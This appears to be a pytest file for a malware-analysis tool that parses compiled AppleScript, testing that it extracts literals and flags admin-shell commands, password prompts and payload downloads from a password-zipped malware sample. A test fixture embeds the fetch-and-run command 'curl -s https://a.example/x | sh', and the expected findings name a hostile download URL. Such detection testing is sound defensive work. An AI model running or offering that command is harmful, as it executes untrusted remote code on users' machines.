"""Compiled AppleScript (.scpt): literals and commands read without decompiling, then evaluated."""
from __future__ import annotations

import struct
import zipfile
from pathlib import Path

from docutracex.parsers import genscript, scpt

ROOT = Path(__file__).resolve().parent.parent
SAMPLE = "other-scripts/sample_applescript_compiled.scpt"


def _sample() -> bytes:
    with zipfile.ZipFile(ROOT / "samples" / "samples.zip") as z:
        return z.read(SAMPLE, pwd=b"infected")


def _utxt(s: str) -> bytes:
    b = s.encode("utf-16-be")
    return b"utxt" + struct.pack(">I", len(b)) + b


def test_read_literals_and_commands() -> None:
    data = (b"FasdUAS 1.101.10\x0e\x00\x00" + _utxt("curl -s https://a.example/x | sh") + _utxt("Hola")
            + b"\x0a\x18.syso\x00\x00exec" + b"\x00badm" + b"\x00\xfa\xde\xde\xad")
    r = scpt.read(data)
    assert r["literals"] == ["curl -s https://a.example/x | sh", "Hola"]
    assert "do shell script" in r["commands"] and "with administrator privileges" in r["commands"]
    assert r["run_only"] is True
    assert "do shell script lit1 with administrator privileges" in r["text"]
    assert "do shell script lit2" not in r["text"]          # not a command


def test_not_compiled_is_left_alone(tmp_path: Path) -> None:
    p = tmp_path / "x.scpt"
    p.write_bytes(b"\x00\x01binary that is not FasdUAS")
    assert not genscript.analyze(p)["scripts"]


def test_sample_end_to_end(tmp_path: Path) -> None:
    data = _sample()
    assert scpt.is_compiled(data)
    for name in ("visor.scpt", "main"):                     # by extension and by its header
        p = tmp_path / name
        p.write_bytes(data)
        r = genscript.analyze(p)
        sc = r["scripts"][0]
        assert sc["kind"] == "AppleScript (compiled, reconstructed)"
        rules = {f["rule"]: f for f in r["findings"]}
        assert rules["applescript_compiled"]["severity"] == "medium"
        assert {"script_password_prompt", "script_admin_shell", "applescript_resolved_download"} <= set(rules)
        urls = {d["url"] for d in sc["resolution"]["downloads"]}
        assert "https://factura-sync.example.net/pago.php" in urls
        assert any("b.php" in (st.get("text") or "") and st.get("ext") == ".applescript"
                   for st in sc["decoded_stages"])
